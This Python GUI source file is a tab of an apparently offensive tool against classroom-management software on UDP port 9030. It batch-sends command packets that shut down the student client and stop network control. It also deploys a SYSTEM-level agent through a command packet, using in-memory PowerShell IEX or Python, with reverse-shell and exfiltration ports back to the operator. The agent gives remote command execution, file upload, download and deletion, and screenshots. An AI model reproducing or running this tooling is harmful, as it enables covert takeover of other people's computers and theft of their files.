# -*- coding: utf-8 -*-
"""网络页签：9030（命令 + Agent）、8045、ARP。"""
from __future__ import annotations

import json
import os
import threading
import time
import tkinter as tk
from tkinter import filedialog, ttk

from ..catalog import lisshelper8045 as L
from ..catalog import mmpc9030 as M
from ..core import net as NET
from ..services import arp as ARP
from ..services import lisshelper as LS
from ..services import agent_py as AP
from ..services import mmpc9030 as S
from .scan_dialog import ScanDialog
from .widgets import CommandTable, FormBuilder, LogPanel, labeled_entry


class Mmpc9030Tab(ttk.Frame):
    def __init__(self, parent, app):
        ttk.Frame.__init__(self, parent, padding=4)
        self.app = app
        self.agent = None
        self.session = None
        self.nb = ttk.Notebook(self)
        self.nb.pack(fill="both", expand=True)
        self.cmd_tab = ttk.Frame(self.nb, padding=4)
        self.agent_tab = ttk.Frame(self.nb, padding=4)
        self.nb.add(self.cmd_tab, text="9030 命令")
        self.nb.add(self.agent_tab, text="SYSTEM Agent")
        self._build_commands()
        self._build_agent()

    # ================= 命令页 =================
    def _build_commands(self):
        root = self.cmd_tab
        left = ttk.Frame(root)
        left.grid(row=0, column=0, sticky="nsw", padx=(0, 6))

        # 目标与批量合并成一个输入框：单发取第一个目标，批量发全部。
        # v_batch 仍指向同一个变量，保持旧代码/测试里的引用可用。
        self.v_target = tk.StringVar(value="127.0.0.1")
        self.v_batch = self.v_target
        ttk.Label(left, text="目标/批量").grid(row=0, column=0, sticky="w", padx=(0, 6), pady=2)
        self.e_target = ttk.Entry(left, textvariable=self.v_target, width=24)
        self.e_target.grid(row=0, column=1, sticky="we", pady=2)
        ttk.Button(left, text="扫描局域网…", command=self.scan_lan).grid(
            row=0, column=2, sticky="w", padx=(4, 0))

        self.v_workers = tk.StringVar(value="16")
        ttk.Label(left, text="批量并发").grid(row=1, column=0, sticky="w", padx=(0, 6), pady=2)
        self.e_workers = ttk.Entry(left, textvariable=self.v_workers, width=6)
        self.e_workers.grid(row=1, column=1, sticky="w", pady=2)
        self.v_auth = tk.BooleanVar(value=False)
        ttk.Checkbutton(left, text="已获授权", variable=self.v_auth).grid(
            row=1, column=2, sticky="w", padx=(4, 0))

        self.lbl_batch = ttk.Label(left, text="", foreground="#666666")
        self.lbl_batch.grid(row=2, column=0, columnspan=3, sticky="w")
        self.table = CommandTable(left, [(c["type"], c["desc"], c["risk"]) for c in M.COMMANDS],
                                  on_select=self._select_cmd)
        self.table.grid(row=3, column=0, columnspan=3, sticky="nsew", pady=4)
        left.rowconfigure(3, weight=1)
        left.columnconfigure(1, weight=1)
        self.v_target.trace_add("write", lambda *_a: self._update_batch_hint())

        mid = ttk.Frame(root)
        mid.grid(row=0, column=1, sticky="nsew", padx=(0, 6))
        mid.columnconfigure(0, weight=1)

        # 1) 预设组合置顶：一键组合优先于单条参数
        preset_box = ttk.LabelFrame(mid, text="预设组合", padding=4)
        preset_box.grid(row=0, column=0, sticky="we")
        self.preset_buttons = {}
        labels = [("probe", "安全探测"), ("exit-student", "学生端退出"),
                  ("restore", "恢复守护"), ("verify-system", "SYSTEM 验证"),
                  ("stop-net-control", "停止网络管控")]
        for i, (key, label) in enumerate(labels):
            b = ttk.Button(preset_box, text=label,
                           command=lambda k=key: self.run_preset(k))
            b.grid(row=i // 3, column=i % 3, sticky="we", padx=2, pady=1)
            self.preset_buttons[key] = b
        self.btn_preset_stop = ttk.Button(preset_box, text="停止预设",
                                          command=self.stop_preset, state="disabled")
        self.btn_preset_stop.grid(row=1, column=2, sticky="we", padx=2, pady=1)
        for c in range(3):
            preset_box.columnconfigure(c, weight=1)
        self._preset_busy = False
        self._preset_stop = threading.Event()

        # 2) 参数：当前命令的字段
        self.form_holder = ttk.LabelFrame(mid, text="参数", padding=6)
        self.form_holder.grid(row=1, column=0, sticky="we", pady=(6, 0))
        self.form = None

        # 3) 报文正文：参数详情放下面
        body_box = ttk.LabelFrame(mid, text="报文正文", padding=4)
        body_box.grid(row=2, column=0, sticky="nsew", pady=(6, 0))
        body_box.rowconfigure(0, weight=1)
        body_box.columnconfigure(0, weight=1)
        mid.rowconfigure(2, weight=1)
        self.v_preview = tk.Text(body_box, height=8, wrap="word", font=("Consolas", 9))
        self.v_preview.grid(row=0, column=0, sticky="nsew")
        self.lbl_size = ttk.Label(mid, text="", foreground="#666666")
        self.lbl_size.grid(row=3, column=0, sticky="w", pady=(2, 0))

        right = ttk.Frame(root)
        right.grid(row=0, column=2, sticky="nsew")
        right.columnconfigure(0, weight=1)
        right.rowconfigure(1, weight=1)

        # 发送报文：发送动作紧贴日志上方，便于边发边看回包
        send_box = ttk.LabelFrame(right, text="发送报文", padding=4)
        send_box.grid(row=0, column=0, sticky="we")
        ttk.Button(send_box, text="发送", command=self.send_current).pack(side="left")
        ttk.Button(send_box, text="发送到批量", command=self.send_batch).pack(side="left", padx=4)
        self.v_want = tk.BooleanVar(value=True)
        ttk.Checkbutton(send_box, text="等待回包", variable=self.v_want).pack(side="left", padx=6)

        log_box = ttk.LabelFrame(right, text="日志", padding=4)
        log_box.grid(row=1, column=0, sticky="nsew", pady=(6, 0))
        log_box.rowconfigure(0, weight=1)
        log_box.columnconfigure(0, weight=1)
        self.log = LogPanel(log_box, height=20)
        self.log.grid(row=0, column=0, sticky="nsew")
        ttk.Button(log_box, text="清空", command=self.log.clear).grid(
            row=1, column=0, sticky="e", pady=(2, 0))

        root.rowconfigure(0, weight=1)
        root.columnconfigure(1, weight=1)
        root.columnconfigure(2, weight=1)
        self._select_cmd(M.COMMANDS[0]["type"])
        self._update_batch_hint()

    def _select_cmd(self, type_name):
        cmd = M.get(type_name) or M.COMMANDS[0]
        for w in self.form_holder.winfo_children():
            w.destroy()
        fields = [{"name": f[0], "kind": "str", "default": f[1], "hint": f[2]}
                  for f in cmd["fields"]]
        self.form = FormBuilder(self.form_holder, fields)
        self.form.pack(fill="x")
        for var in self.form.vars.values():
            var.trace_add("write", lambda *_a: self._refresh_preview())
        self.current = cmd
        self._refresh_preview()

    def _current_obj(self):
        if self.form is None:
            raise ValueError("未选择命令")
        return S.build_payload(self.current, self.form.get())

    def _refresh_preview(self):
        try:
            obj = self._current_obj()
            text = S.serialize(obj)
            self.v_preview.delete("1.0", "end")
            self.v_preview.insert("1.0", json.dumps(obj, ensure_ascii=False, indent=2))
            ok, size, msg = S.check_payload(obj)
            self.lbl_size.config(text="%d 字节 / 上限 %d  %s" % (size, S.MAX_PAYLOAD, "" if ok else msg),
                                 foreground="#1e7b34" if ok else "#b00020")
        except Exception as exc:
            self.lbl_size.config(text=str(exc), foreground="#b00020")

    def _guard(self, risk):
        if risk in ("高", "极高") and not self.v_auth.get():
            self.log.log("高危命令需勾选「已获授权」", "err")
            return False
        return True

    def _do_send(self, host):
        obj = self._current_obj()
        ok, size, msg = S.check_payload(obj)
        if not ok:
            self.log.log(msg, "err")
            return
        want = bool(self.v_want.get()) and bool(self.current.get("replies"))
        label = self.current["type"]

        # 网络 I/O 一律放到后台线程：绝不在 Tk 主线程里等超时（否则界面会假死）
        def work():
            return S.send_one(host, S.UDP_PORT, obj, timeout=1.5,
                              want_reply=want, drain=False)

        def done(res):
            if res["error"]:
                self.log.log("%s: %s" % (host, res["error"]), "err")
                return
            self.log.log("→ %s %s (%d B)" % (host, label, res["bytes"]), "done")
            for rep in res["replies"]:
                self.log.log("   ← %s %r" % (rep["from"], rep["text"]), "info")
            if want and not res["replies"]:
                self.log.log("   ← %s 无回包（超时）" % host, "warn")

        self.app.bg.submit(work, on_done=done,
                           on_error=lambda exc: self.log.log("发送失败: %s" % exc, "err"))

    def _targets(self):
        """解析「目标/批量」输入框里的全部目标。"""
        return NET.parse_targets(self.v_target.get().strip())

    def send_current(self):
        if not self._guard(self.current.get("risk")):
            return
        try:
            targets = self._targets()
        except Exception as exc:
            self.log.log("目标解析失败: %s" % exc, "err")
            return
        if not targets:
            self.log.log("请先填写目标 IP", "err")
            return
        if len(targets) > 1:
            self.log.log("已填 %d 个目标，单发只发第一个 %s（全部发送请用「发送到批量」）" % (
                len(targets), targets[0]), "warn")
        self._do_send(targets[0])

    def _batch_targets(self):
        return self._targets()

    def _batch_workers(self):
        try:
            return max(1, min(128, int(self.v_workers.get())))
        except (AttributeError, ValueError):
            return 16

    def _update_batch_hint(self):
        try:
            targets = self._batch_targets()
            if len(targets) <= 1:
                text = "将发送到 1 个目标（单发）"
            else:
                text = "共 %d 个目标：单发只发第一个，批量全发，并发 %d" % (
                    len(targets), self._batch_workers())
            if any(":" in t for t in targets):
                text += "（只填主机/IP，端口固定 9030）"
            self.lbl_batch.config(text=text)
        except Exception as exc:
            self.lbl_batch.config(text="目标解析失败: %s" % exc)

    def send_batch(self):
        if not self._guard(self.current.get("risk")):
            return
        try:
            obj = self._current_obj()
        except Exception as exc:
            self.log.log(str(exc), "err")
            return
        targets = self._batch_targets()
        if not targets:
            self.log.log("没有目标", "err")
            return
        want = bool(self.v_want.get()) and bool(self.current.get("replies"))

        workers = self._batch_workers()
        self._batch_t0 = time.time()
        self.log.log("批量发送：%d 个目标，并发 %d" % (len(targets), workers), "info")

        def work():
            return S.send_many(targets, obj, port=S.UDP_PORT, timeout=1.5,
                               want_reply=want, workers=workers, drain=False)
        self.app.bg.submit(
            work,
            on_done=lambda rows: self._after_batch(rows, want),
            on_error=lambda exc: self.log.log("批量发送失败: %s" % exc, "err"))

    def _after_batch(self, rows, want):
        ok = fail = replies = 0
        for host, res in rows:
            if res["error"]:
                fail += 1
                self.log.log("→ %s 失败: %s" % (host, res["error"]), "err")
                continue
            ok += 1
            self.log.log("→ %s %s (%d B)" % (host, self.current["type"], res["bytes"]), "done")
            for rep in res["replies"]:
                replies += 1
                self.log.log("   ← %s %r" % (rep["from"], rep["text"]), "info")
            if want and not res["replies"]:
                self.log.log("   ← %s 无回包（超时）" % host, "warn")
        cost = ""
        if getattr(self, "_batch_t0", None):
            cost = "，耗时 %.1f s" % (time.time() - self._batch_t0)
            self._batch_t0 = None
        self.log.log("批量完成: %d 个目标，成功 %d，失败 %d，回包 %d%s" % (
            len(rows), ok, fail, replies, cost), "done" if not fail else "warn")

    def scan_lan(self):
        def use(hosts):
            if not hosts:
                return
            self.v_target.set(", ".join(hosts))
            self.log.log("扫描选中 %d 台，已填入「目标/批量」" % len(hosts), "done")
        ScanDialog(self.winfo_toplevel(), use, title="扫描局域网 → 9030 批量",
                   defaults={"mode": "udp9030"})

    # ---- 预设组合 ------------------------------------------------------
    def run_preset(self, key):
        preset = M.preset(key)
        if preset is None:
            self.log.log("未知预设: %s" % key, "err")
            return
        if self._preset_busy:
            self.log.log("上一组预设仍在执行，请先等待或点“停止预设”", "warn")
            return
        if not self._guard(preset.get("risk", "中")):
            return
        if preset.get("confirm") and not self.app.confirm(preset["confirm"]):
            return
        targets = self._batch_targets()
        if not targets:
            self.log.log("没有目标（填写上方目标或批量）", "err")
            return
        self._preset_busy = True
        self._preset_stop.clear()
        for b in self.preset_buttons.values():
            b.state(["disabled"])
        self.btn_preset_stop.state(["!disabled"])
        self.log.log("预设「%s」开始：%d 个目标，%d 个步骤" % (
            preset["name"], len(targets), len(preset["steps"])), "head")

        workers = self._batch_workers()
        nsteps = len(preset["steps"])
        self._preset_t0 = time.time()
        self.log.log("并发 %d（同机步骤仍严格按序）" % workers, "info")

        def work():
            return S.run_preset_many(
                preset, targets, port=S.UDP_PORT, timeout=1.5, workers=workers,
                stop_event=self._preset_stop,
                on_step=lambda host, idx, step, res:
                self._preset_step(host, idx, nsteps, step, res),
                on_progress=lambda d, t: self._preset_progress(preset, d, t))
        self.app.bg.submit(work, on_done=lambda out: self._preset_done(preset, out),
                           on_error=lambda exc: self._preset_error(exc))

    def _preset_progress(self, preset, done, total):
        def show():
            try:
                self.lbl_batch.config(text="预设「%s」已完成 %d/%d 台" % (
                    preset["name"], done, total))
            except Exception:
                pass
        self.app.bg.post(show)

    def _preset_step(self, host, idx, n, step, res):
        head = "  → %s [%d/%d] %s" % (host, idx + 1, n, step["type"])
        if res["error"]:
            self.app.bg.post(lambda: self.log.log(head + "  失败: " + res["error"], "err"))
            return
        self.app.bg.post(lambda: self.log.log(head, "info"))
        for rep in res["replies"]:
            text = "     ← %s %r" % (rep["from"], rep["text"])
            self.app.bg.post(lambda t=text: self.log.log(t, "done"))

    def _preset_done(self, preset, out):
        stopped = self._preset_stop.is_set()
        self._preset_busy = False
        self._preset_stop.clear()
        for b in self.preset_buttons.values():
            b.state(["!disabled"])
        self.btn_preset_stop.state(["disabled"])
        hosts = len(out)
        steps = sum(len(rows) for _h, rows in out)
        fails = sum(1 for _h, rows in out for _s, r in rows if r["error"])
        cost = ""
        if getattr(self, "_preset_t0", None):
            cost = "，耗时 %.1f s" % (time.time() - self._preset_t0)
            self._preset_t0 = None
        self.log.log("预设「%s」完成：%d 台，%d 条报文，失败 %d%s%s" % (
            preset["name"], hosts, steps, fails, cost,
            "（已停止）" if stopped else ""),
            "done" if not fails else "warn")

    def _preset_error(self, exc):
        self._preset_busy = False
        for b in self.preset_buttons.values():
            b.state(["!disabled"])
        self.btn_preset_stop.state(["disabled"])
        self.log.log("预设执行失败: %s" % exc, "err")

    def stop_preset(self):
        self._preset_stop.set()
        self.log.log("已请求停止预设…", "warn")

    # ================= Agent 页 =================
    AGENT_PRESETS = (
        ("whoami · 当前身份", "whoami"),
        ("hostname · 主机名", "hostname"),
        ("ipconfig · 网络配置", "ipconfig /all"),
        ("systeminfo · 系统信息", "systeminfo"),
        ("ver · 系统版本", "ver"),
        ("tasklist · 进程列表", "tasklist"),
        ("netstat · 监听端口", "netstat -ano | findstr LISTENING"),
        ("query user · 登录用户", "query user"),
        ("sc · 运行中的服务", "sc query state= running"),
        ("netsh · 防火墙状态", "netsh advfirewall show allprofiles state"),
        ("sc oenetlimit · 网络管控服务", "sc query oenetlimit"),
        ("tasklist · 学生端进程", "tasklist | findstr /I \"Student MMPC MultiClient MultiCast\""),
    )
    AGENT_CMDS = ("whoami", "hostname", "ipconfig /all", "systeminfo", "ver",
                  "tasklist", "netstat -ano | findstr LISTENING", "query user",
                  "sc query state= running", "sc query oenetlimit",
                  "netsh advfirewall show allprofiles state")

    def _build_agent(self):
        root = self.agent_tab
        self.agent = None
        self.session = None
        self._deploying = False
        self._hist = []
        self._hist_pos = 0
        self._entries = {}
        self._cur_path = ""
        self._watch_stop = threading.Event()
        self._xfer_busy = False

        # ---- 投放与连接 ----
        top = ttk.LabelFrame(root, text="投放与连接", padding=6)
        top.grid(row=0, column=0, sticky="we")
        # 「目标/批量」可能是列表，Agent 页初值只取第一个
        try:
            _ahost0 = (self._targets() or [""])[0]
        except Exception:
            _ahost0 = ""
        self.v_ahost = tk.StringVar(value=_ahost0)
        labeled_entry(top, "目标", self.v_ahost, width=16, row=0)
        self.btn_deploy = ttk.Button(top, text="投放 Agent", command=self.deploy)
        self.btn_deploy.grid(row=0, column=2, padx=(6, 2))
        self.btn_cancel = ttk.Button(top, text="取消", width=6, command=self.cancel_deploy,
                                     state="disabled")
        self.btn_cancel.grid(row=0, column=3, padx=2)
        self.btn_bye = ttk.Button(top, text="断开", width=6, command=self.disconnect,
                                  state="disabled")
        self.btn_bye.grid(row=0, column=4, padx=2)
        self.lbl_state = ttk.Label(top, text="● 未连接", foreground="#666666")
        self.lbl_state.grid(row=0, column=5, padx=(10, 4))
        ttk.Checkbutton(top, text="已获授权", variable=self.v_auth).grid(
            row=0, column=6, padx=(4, 0))

        adv = ttk.Frame(top)
        adv.grid(row=1, column=0, columnspan=7, sticky="we", pady=(4, 0))
        self.v_auto_port = tk.BooleanVar(value=True)
        ttk.Checkbutton(adv, text="自动端口", variable=self.v_auto_port,
                        command=self._toggle_ports).grid(row=0, column=0, sticky="w")
        self.v_http = tk.StringVar(value="8080")
        self.v_exfil = tk.StringVar(value="")
        self.v_rev = tk.StringVar(value="4444")
        self.v_wait = tk.StringVar(value="120")
        ttk.Label(adv, text="脚本HTTP").grid(row=0, column=1, padx=(8, 2))
        self.e_http = ttk.Entry(adv, textvariable=self.v_http, width=6)
        self.e_http.grid(row=0, column=2)
        ttk.Label(adv, text="回传HTTP").grid(row=0, column=3, padx=(8, 2))
        self.e_exfil = ttk.Entry(adv, textvariable=self.v_exfil, width=6)
        self.e_exfil.grid(row=0, column=4)
        ttk.Label(adv, text="反连").grid(row=0, column=5, padx=(8, 2))
        self.e_rev = ttk.Entry(adv, textvariable=self.v_rev, width=6)
        self.e_rev.grid(row=0, column=6)
        ttk.Label(adv, text="等待(秒)").grid(row=0, column=7, padx=(8, 2))
        self.e_wait = ttk.Entry(adv, textvariable=self.v_wait, width=5)
        self.e_wait.grid(row=0, column=8)
        self.lbl_ports = ttk.Label(adv, text="端口: 自动挑选", foreground="#666666")
        self.lbl_ports.grid(row=0, column=9, padx=(10, 0))

        ttk.Label(adv, text="目标端模式").grid(row=2, column=0, sticky="w", pady=(4, 0))
        self.v_mode = tk.StringVar(value="PowerShell")
        self.cb_mode = ttk.Combobox(adv, textvariable=self.v_mode,
                                    values=["PowerShell", "Python"],
                                    state="readonly", width=11)
        self.cb_mode.grid(row=2, column=1, columnspan=2, sticky="w", pady=(4, 0))
        self.cb_mode.bind("<<ComboboxSelected>>", self._mode_changed)
        ttk.Label(adv, text="解释器").grid(row=2, column=3, padx=(8, 2), pady=(4, 0))
        self.v_interp = tk.StringVar(value="auto")
        self.cb_interp = ttk.Combobox(adv, textvariable=self.v_interp,
                                      values=list(AP.PY_INTERPS), state="disabled",
                                      width=9)
        self.cb_interp.grid(row=2, column=4, sticky="w", pady=(4, 0))
        self.lbl_mode_hint = ttk.Label(
            adv, text="PowerShell：IEX 内存执行，兼容性最好",
            foreground="#666666")
        self.lbl_mode_hint.grid(row=2, column=5, columnspan=5,
                                sticky="w", padx=(8, 0), pady=(4, 0))
        self._toggle_ports()
        self._mode_changed()

        # ---- 三个子页 ----
        nb = ttk.Notebook(root)
        nb.grid(row=1, column=0, sticky="nsew", pady=(6, 0))
        self.agent_nb = nb
        self._build_agent_cmd(nb)
        self._build_agent_files(nb)
        self._build_agent_log(nb)

        self.prog = ttk.Progressbar(root, mode="determinate", maximum=100)
        self.prog.grid(row=2, column=0, sticky="we", pady=(4, 0))
        self.lbl_xfer = ttk.Label(root, text="", foreground="#666666")
        self.lbl_xfer.grid(row=3, column=0, sticky="w")
        root.rowconfigure(1, weight=1)
        root.columnconfigure(0, weight=1)

    def _mode_changed(self, _evt=None):
        py = self.v_mode.get() == "Python"
        self.cb_interp.configure(state="readonly" if py else "disabled")
        if py:
            self.lbl_mode_hint.config(
                text="Python：不依赖执行策略；auto 依次尝试 python / py -3 / python3")
        else:
            self.lbl_mode_hint.config(
                text="PowerShell：IEX 内存执行，兼容性最好")

    def _mode(self):
        return "python" if self.v_mode.get() == "Python" else "powershell"

    def _toggle_ports(self):
        state = "disabled" if self.v_auto_port.get() else "normal"
        for w in (self.e_http, self.e_exfil, self.e_rev):
            w.configure(state=state)

    # ---- 命令终端 ------------------------------------------------------
    def _build_agent_cmd(self, nb):
        f = ttk.Frame(nb, padding=4)
        nb.add(f, text="命令终端")
        bar = ttk.Frame(f)
        bar.grid(row=0, column=0, sticky="we")
        ttk.Label(bar, text="预设").grid(row=0, column=0, sticky="w")
        self.v_preset = tk.StringVar(value="")
        self.cb_preset = ttk.Combobox(bar, textvariable=self.v_preset,
                                      values=[p[0] for p in self.AGENT_PRESETS],
                                      state="readonly", width=26)
        self.cb_preset.grid(row=0, column=1, sticky="w", padx=(4, 8))
        self.cb_preset.bind("<<ComboboxSelected>>", self._preset_pick)
        ttk.Label(bar, text="命令").grid(row=0, column=2, sticky="w")
        self.v_cmd = tk.StringVar(value="whoami")
        self.e_cmd = ttk.Entry(bar, textvariable=self.v_cmd)
        self.e_cmd.grid(row=0, column=3, sticky="we", padx=4)
        self.e_cmd.bind("<Return>", lambda _e: self._exec())
        self.e_cmd.bind("<Up>", self._hist_up)
        self.e_cmd.bind("<Down>", self._hist_down)
        ttk.Button(bar, text="执行", width=7, command=self._exec).grid(row=0, column=4)
        ttk.Button(bar, text="清空输出", width=9,
                   command=self._clear_out).grid(row=0, column=5, padx=(6, 0))
        ttk.Button(bar, text="复制", width=6,
                   command=self._copy_out).grid(row=0, column=6, padx=2)
        ttk.Button(bar, text="保存会话", width=9,
                   command=self._save_out).grid(row=0, column=7, padx=2)
        bar.columnconfigure(3, weight=1)
        ttk.Label(f, text="↑↓ 取历史，Enter 直接执行；命令按 cmd.exe 语法执行（不是 PowerShell），输出为追加模式。",
                  foreground="#666666").grid(row=1, column=0, sticky="w", pady=(2, 2))
        box = ttk.Frame(f)
        box.grid(row=2, column=0, sticky="nsew")
        # 命令终端用黑底终端配色（浅色文字 + 深色选区），与右侧浅色日志区分开
        self.out_text = tk.Text(box, height=14, wrap="word", font=("Consolas", 9),
                                background="#0c0c0c", foreground="#d4d4d4",
                                insertbackground="#ffffff",
                                selectbackground="#264f78", selectforeground="#ffffff",
                                borderwidth=0, highlightthickness=1,
                                highlightbackground="#3c3c3c", highlightcolor="#3c3c3c")
        self.out_text.tag_configure("prompt", foreground="#4ec9b0")   # "$ 命令" 回显
        self.out_text.tag_configure("err", foreground="#f48771")
        obar = ttk.Scrollbar(box, orient="vertical", command=self.out_text.yview)
        self.out_text.configure(yscrollcommand=obar.set)
        self.out_text.grid(row=0, column=0, sticky="nsew")
        obar.grid(row=0, column=1, sticky="ns")
        box.rowconfigure(0, weight=1)
        box.columnconfigure(0, weight=1)
        f.rowconfigure(2, weight=1)
        f.columnconfigure(0, weight=1)

    def _preset_pick(self, _evt=None):
        name = self.v_preset.get()
        for label, cmd in self.AGENT_PRESETS:
            if label == name:
                self.v_cmd.set(cmd)
                self.e_cmd.focus_set()
                return

    def _hist_up(self, _evt=None):
        if not self._hist:
            return "break"
        self._hist_pos = max(0, self._hist_pos - 1)
        self.v_cmd.set(self._hist[self._hist_pos])
        return "break"

    def _hist_down(self, _evt=None):
        if not self._hist:
            return "break"
        self._hist_pos = min(len(self._hist), self._hist_pos + 1)
        self.v_cmd.set("" if self._hist_pos >= len(self._hist)
                       else self._hist[self._hist_pos])
        return "break"

    def _exec(self):
        if not self._need():
            return
        cmd = self.v_cmd.get().strip()
        if not cmd:
            return
        self._hist.append(cmd)
        self._hist_pos = len(self._hist)
        self._append_out("\n$ %s\n" % cmd, tag="prompt")
        agent = self.agent
        self._run(lambda: agent.exec_cmd(cmd), on_done=self._append_out)

    def _append_out(self, text, tag=None):
        if text is None:
            return
        if not isinstance(text, str):
            text = json.dumps(text, ensure_ascii=False, default=str)
        # Windows 侧输出是 CRLF，Tk 的 Text 会把 \r 画成小方块，先归一化
        if "\r" in text:
            text = text.replace("\r\n", "\n").replace("\r", "\n")
        tags = (tag,) if tag else ()
        self.out_text.insert("end", text, tags)
        if not text.endswith("\n"):
            self.out_text.insert("end", "\n", tags)
        self.out_text.see("end")

    def _clear_out(self):
        self.out_text.delete("1.0", "end")

    def _copy_out(self):
        text = self.out_text.get("1.0", "end").strip()
        self.clipboard_clear()
        self.clipboard_append(text)
        self._alog("已复制输出 %d 字符到剪贴板" % len(text), "info")

    def _save_out(self):
        path = filedialog.asksaveasfilename(defaultextension=".txt",
                                            initialfile="agent_session.txt",
                                            filetypes=[("文本", "*.txt"), ("全部", "*.*")])
        if not path:
            return
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(self.out_text.get("1.0", "end"))
        self._alog("会话已保存 %s" % path, "done")

    # ---- 文件浏览 ------------------------------------------------------
    def _build_agent_files(self, nb):
        f = ttk.Frame(nb, padding=4)
        nb.add(f, text="文件浏览")
        self.agent_files_tab = f
        bar = ttk.Frame(f)
        bar.grid(row=0, column=0, sticky="we")
        ttk.Label(bar, text="路径").grid(row=0, column=0, sticky="w")
        self.v_remote_path = tk.StringVar(value=r"C:\\Windows")
        self.e_path = ttk.Entry(bar, textvariable=self.v_remote_path)
        self.e_path.grid(row=0, column=1, sticky="we", padx=4)
        self.e_path.bind("<Return>", lambda _e: self._enter_path())
        ttk.Button(bar, text="↑", width=3, command=self._up_dir).grid(row=0, column=2)
        ttk.Button(bar, text="进入", width=6,
                   command=self._enter_path).grid(row=0, column=3, padx=2)
        ttk.Button(bar, text="刷新", width=6,
                   command=self._refresh).grid(row=0, column=4, padx=2)
        bar.columnconfigure(1, weight=1)

        box = ttk.Frame(f)
        box.grid(row=1, column=0, sticky="nsew", pady=(4, 0))
        self.tree_files = ttk.Treeview(box, columns=("name", "size", "mtime"),
                                       show="headings", height=10)
        for col, width in (("name", 320), ("size", 90), ("mtime", 150)):
            self.tree_files.heading(col, text=col)
            self.tree_files.column(col, width=width, anchor="w")
        fbar = ttk.Scrollbar(box, orient="vertical", command=self.tree_files.yview)
        self.tree_files.configure(yscrollcommand=fbar.set)
        self.tree_files.grid(row=0, column=0, sticky="nsew")
        fbar.grid(row=0, column=1, sticky="ns")
        self.tree_files.bind("<Double-1>", self._open_selected)
        self.tree_files.bind("<Return>", self._open_selected)
        box.rowconfigure(0, weight=1)
        box.columnconfigure(0, weight=1)

        btns = ttk.Frame(f)
        btns.grid(row=2, column=0, sticky="we", pady=(4, 0))
        for text, fn in (("下载", self._download), ("上传", self._upload),
                         ("新建目录", self._mkdir), ("重命名", self._rename),
                         ("复制到", self._copy_to), ("删除", self._delete),
                         ("截图", self._shot), ("复制路径", self._copy_remote)):
            ttk.Button(btns, text=text, command=fn).pack(side="left", padx=(0, 4))
        self.lbl_files = ttk.Label(f, text="双击目录进入，双击文件下载", foreground="#666666")
        self.lbl_files.grid(row=3, column=0, sticky="w", pady=(2, 0))
        f.rowconfigure(1, weight=1)
        f.columnconfigure(0, weight=1)

    def _build_agent_log(self, nb):
        f = ttk.Frame(nb, padding=4)
        nb.add(f, text="会话日志")
        self.alog = LogPanel(f, height=14)
        self.alog.pack(fill="both", expand=True)
        ttk.Button(f, text="清空", command=self.alog.clear).pack(anchor="e", pady=(4, 0))

    # ---- 状态与投放 ----------------------------------------------------
    def _agent_state(self, text, color="#666666"):
        self.lbl_state.config(text=text, foreground=color)

    def _alog(self, text, tag="info"):
        panel = getattr(self, "alog", None)
        if panel is not None:
            self.app.bg.post(lambda: panel.log(text, tag))

    def deploy(self):
        if not self.v_auth.get():
            self.log.log("投放 Agent 需勾选「已获授权」", "err")
            return
        if self._deploying:
            self.log.log("正在投放中，请等待或点「取消」", "warn")
            return
        host = self.v_ahost.get().strip()
        if not host:
            self.log.log("请先填写目标 IP", "err")
            return
        try:
            wait = max(10, int(self.v_wait.get() or 120))
        except ValueError:
            wait = 120
        auto = self.v_auto_port.get()
        try:
            http = 0 if auto else int(self.v_http.get() or 8080)
            rev = 0 if auto else int(self.v_rev.get() or 4444)
            exfil = 0 if auto else int(self.v_exfil.get() or 0)
        except ValueError:
            self.log.log("端口必须是整数", "err")
            return
        ip = self.app.local_ip()
        self._deploying = True
        self.btn_deploy.config(state="disabled")
        self.btn_cancel.config(state="normal")
        self._agent_state("● 投放中…", "#b26a00")
        self._alog("本机地址 %s；目标 %s" % (ip, host), "info")

        mode = self._mode()
        interp = self.v_interp.get() or "auto"
        self._alog("目标端模式：%s%s" % (mode, "（解释器 %s）" % interp if mode == "python" else ""),
                   "info")

        def work():
            if self.session is not None:
                self.session.stop()
            sess = S.AgentSession(bind="0.0.0.0", http_port=http, rev_port=rev,
                                  exfil_port=exfil, accept_timeout=wait,
                                  on_log=self._alog, on_agent=self._agent_ready,
                                  mode=mode, interp=interp)
            ports = sess.start(ip)
            res = S.deploy_agent_cmd3(host, sess.cmd3(ip))
            return sess, ports, res

        self.app.bg.submit(work, on_done=self._deploy_sent, on_error=self._deploy_failed)

    def _deploy_sent(self, payload):
        sess, ports, res = payload
        self.session = sess
        self.lbl_ports.config(text="端口: 脚本 %d / 回传 %d / 反连 %d · %s"
                             % (ports["http"], ports["exfil"], ports["rev"],
                                "Python" if self._mode() == "python" else "PowerShell"))
        self._alog("killallproc → sent=%s err=%s" % (res.get("sent"), res.get("error")),
                   "warn" if not res.get("sent") else "info")
        if not res.get("sent"):
            self._deploy_failed(IOError(res.get("error") or "UDP 发送失败"))
            return
        self._agent_state("● 等待反连…", "#b26a00")
        self._start_countdown(ports["rev"])

    def _deploy_failed(self, exc):
        self._deploying = False
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self._agent_state("● 投递失败", "#b00020")
        self._alog("投放失败: %s" % exc, "err")
        self.log.log("Agent 投放失败: %s" % exc, "err")

    def _start_countdown(self, rev_port):
        # Tk 变量必须在主线程读取（工作线程读 StringVar 会偶发假死）
        try:
            limit = max(10, int(self.v_wait.get() or 120))
        except (AttributeError, ValueError):
            limit = 120

        def loop():
            for left in range(limit, 0, -1):
                if self.agent is not None or self.session is None:
                    return
                tag = "#b26a00"
                self.app.bg.post(lambda l=left: self._agent_state(
                    "● 等待反连 %ds（端口 %d）" % (l, rev_port), tag))
                if self._watch_stop.wait(1.0):
                    return
            if self.agent is None:
                self.app.bg.post(lambda: self._deploy_timeout())
        self._watch_stop.clear()
        threading.Thread(target=loop, name="agent-countdown", daemon=True).start()

    def _deploy_timeout(self):
        self._deploying = False
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self._agent_state("● 反连超时", "#b00020")
        self._alog("等待反连超时：检查目标是否能访问本机端口、PowerShell 是否被策略拦截；"
                   "可点「投放 Agent」重试", "err")

    def _agent_ready(self, agent):
        self.agent = agent
        self.app.bg.post(self._on_online)

    def _on_online(self):
        self._deploying = False
        self._watch_stop.set()
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self.btn_bye.config(state="normal")
        greeting = (self.agent.greeting or "").replace("HELLO ", "")
        self._agent_state("● 已连接 %s" % greeting, "#1e7b34")
